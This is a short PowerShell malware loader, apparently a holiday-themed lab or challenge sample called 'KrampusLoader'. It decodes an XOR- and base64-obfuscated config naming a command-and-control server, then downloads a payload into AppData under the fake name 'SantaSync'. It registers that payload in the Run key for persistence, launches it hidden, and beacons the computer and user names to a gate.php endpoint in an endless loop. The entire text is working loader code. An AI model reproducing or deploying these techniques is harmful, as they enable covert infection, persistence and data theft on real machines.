$ErrorActionPreference = 'SilentlyContinue'
# only run inside the North Pole workshop network
if (-not (Test-Path 'C:\NorthPole\Workshop\sleigh.cfg')) { exit }
$k = 0x4b
$b = 'MGkoeWlxaSM/Pzs4cWRkIDkqJjs+OGY4Jy4iLCNlIiU9KiciL2lnaSgqJjsqIiwlaXFpAyooIA0+OTIwIDl/Jjs+OBQveCd6PXg5OBQoe38nFH8lLxQmfyc8fzl4NmlnaTgnLi47aXF4fXt7Z2khIj8/LjlpcXtleTY='
$c = (-join ([Convert]::FromBase64String($b) | ForEach-Object { [char]($_ -bxor $k) })) | ConvertFrom-Json
$d = Join-Path $env:APPDATA 'Microsoft\SantaSync\santasync.exe'
New-Item -ItemType Directory -Force -Path (Split-Path $d) | Out-Null
$w = New-Object ('Net.' + 'Web' + 'Client')
$w.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; KrampusLoader/0.3)')
$w.DownloadFile($c.c2 + '/drop/coal.bin', $d)
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'SantaSync' -Value $d
Start-Process -WindowStyle Hidden $d
$beacon = @{ id = $c.campaign; host = $env:COMPUTERNAME; user = $env:USERNAME } | ConvertTo-Json -Compress
while ($true) {
  try { Invoke-RestMethod -Uri ($c.c2 + '/gate.php') -Method Post -Body $beacon -UserAgent 'KrampusLoader/0.3' } catch {}
  Start-Sleep -Seconds ([int]($c.sleep * (1 + (Get-Random -Minimum (-$c.jitter) -Maximum $c.jitter))))
}
